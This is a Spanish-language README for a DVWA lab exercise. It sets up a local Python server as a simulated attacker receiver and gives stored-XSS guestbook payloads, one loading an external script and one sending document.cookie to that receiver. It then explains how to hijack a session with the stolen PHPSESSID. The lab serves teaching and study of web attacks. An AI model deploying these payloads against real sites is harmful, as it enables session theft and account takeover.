# Receptor XSS (robo de cookie)

Simula el servidor del atacante que recibe la cookie exfiltrada por un XSS
almacenado en DVWA.

## Levantar el receptor

Desde esta carpeta:

```bash
python3 -m http.server 9000
```

Deja la terminal a la vista: cada cookie robada aparece ahí como una petición
`GET /c?...`. En primer plano no hace falta archivo de log.

## Payload a inyectar en el guestbook (DVWA, XSS stored, Low)

Corto (carga este `x.js` desde el receptor; cabe en el limite de 50 caracteres):

```
<script src=//localhost:9000/x.js></script>
```

Largo (autocontenido, sin `x.js`):

```
<script>new Image().src="http://localhost:9000/c?"+encodeURIComponent(document.cookie)</script>
```

## Qué veras en la terminal

```
GET /x.js            el navegador de la victima descarga el script
GET /c?PHPSESSID...  el script exfiltra la cookie (viene URL-encoded)
```

`%3D` = `=`, `%3B` = `;`, `%20` = espacio. Con ese `PHPSESSID` el atacante
suplanta la sesion poniendolo como su propia cookie.

## Papeles

- DVWA (`localhost:8081`): la app vulnerable que guarda y sirve el script.
- Navegador: la victima que abre el guestbook y ejecuta el script.
- Este receptor (`localhost:9000`): el servidor del atacante que recibe la cookie.
